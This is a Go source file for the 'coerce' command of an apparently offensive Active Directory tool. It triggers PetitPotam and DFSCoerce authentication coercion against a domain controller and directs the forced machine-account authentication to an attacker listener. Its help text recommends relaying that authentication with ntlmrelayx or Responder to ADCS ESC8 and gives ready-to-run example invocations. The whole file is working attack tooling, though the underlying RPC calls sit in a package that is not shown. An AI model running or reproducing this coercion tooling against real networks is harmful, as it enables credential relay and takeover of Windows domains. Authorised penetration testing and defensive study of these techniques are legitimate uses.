package main

import (
	"os"
	"strings"

	"github.com/spf13/cobra"
	"github.com/stingrai-io/stingad/internal/auth"
	"github.com/stingrai-io/stingad/internal/output"
	"github.com/stingrai-io/stingad/pkg/smb"
)

var coerceCmd = &cobra.Command{
	Use:   "coerce",
	Short: "Coerce a target to authenticate to a listener (PetitPotam / DFSCoerce)",
	Long: `Force a target (typically a DC) to authenticate to an attacker-controlled
host over SMB by abusing an RPC method that accepts a UNC path. Capture the
machine-account auth with ntlmrelayx/Responder and relay it (e.g. to ADCS ESC8).

Methods:
  petitpotam  MS-EFSR  EfsRpcOpenFileRaw  (\PIPE\lsarpc, then \PIPE\efsrpc)
  dfscoerce   MS-DFSNM NetrDfsAddStdRoot  (\PIPE\netdfs)
  all         try every method (default)`,
	Example: `  stingad -d corp.local -c 10.13.37.2 -u user -p pass coerce --listener 10.13.37.1
  stingad ... coerce --target dc01.corp.local --listener 10.13.37.1 --method petitpotam`,
	Run: func(cmd *cobra.Command, args []string) {
		target, _ := cmd.Flags().GetString("target")
		listener, _ := cmd.Flags().GetString("listener")
		method, _ := cmd.Flags().GetString("method")

		ctx := auth.GetContext()
		if ctx == nil {
			output.PrintError("not connected to domain")
			os.Exit(1)
		}
		if target == "" {
			target = ctx.DomainController
		}
		if listener == "" {
			output.PrintError("--listener is required (where the target should authenticate)")
			os.Exit(1)
		}

		output.PrintHeader("Authentication Coercion")
		output.PrintInfo("Target:   %s", target)
		output.PrintInfo("Listener: %s", listener)
		output.PrintInfo("Run a capture/relay on the listener first (e.g. ntlmrelayx, Responder).")

		type coercer struct {
			name string
			fn   func() (string, error)
		}
		all := []coercer{
			{"petitpotam", func() (string, error) {
				return smb.CoercePetitPotam(target, ctx.Username, ctx.Password, ctx.Hash, ctx.Domain, listener)
			}},
			{"dfscoerce", func() (string, error) {
				return smb.CoerceDFSCoerce(target, ctx.Username, ctx.Password, ctx.Hash, ctx.Domain, listener)
			}},
		}

		var run []coercer
		switch strings.ToLower(method) {
		case "", "all":
			run = all
		case "petitpotam", "dfscoerce":
			for _, c := range all {
				if c.name == strings.ToLower(method) {
					run = []coercer{c}
				}
			}
		default:
			output.PrintError("unknown --method %q (petitpotam|dfscoerce|all)", method)
			os.Exit(1)
		}

		triggered := 0
		for _, c := range run {
			detail, err := c.fn()
			if err != nil {
				output.PrintWarning("[%s] not triggered: %v", c.name, err)
				continue
			}
			output.PrintSuccess("[%s] coercion fired: %s", c.name, detail)
			triggered++
		}

		if triggered == 0 {
			output.PrintError("No method triggered (target patched, or missing access/path).")
			os.Exit(1)
		}
		output.PrintInfo("Check your listener for the incoming machine-account authentication.")
	},
}

func init() {
	coerceCmd.Flags().String("target", "", "Target host to coerce (default: the DC)")
	coerceCmd.Flags().String("listener", "", "Host the target should authenticate to (required)")
	coerceCmd.Flags().String("method", "all", "petitpotam | dfscoerce | all")
	rootCmd.AddCommand(assignGroup(groupLateral, coerceCmd)...)
}
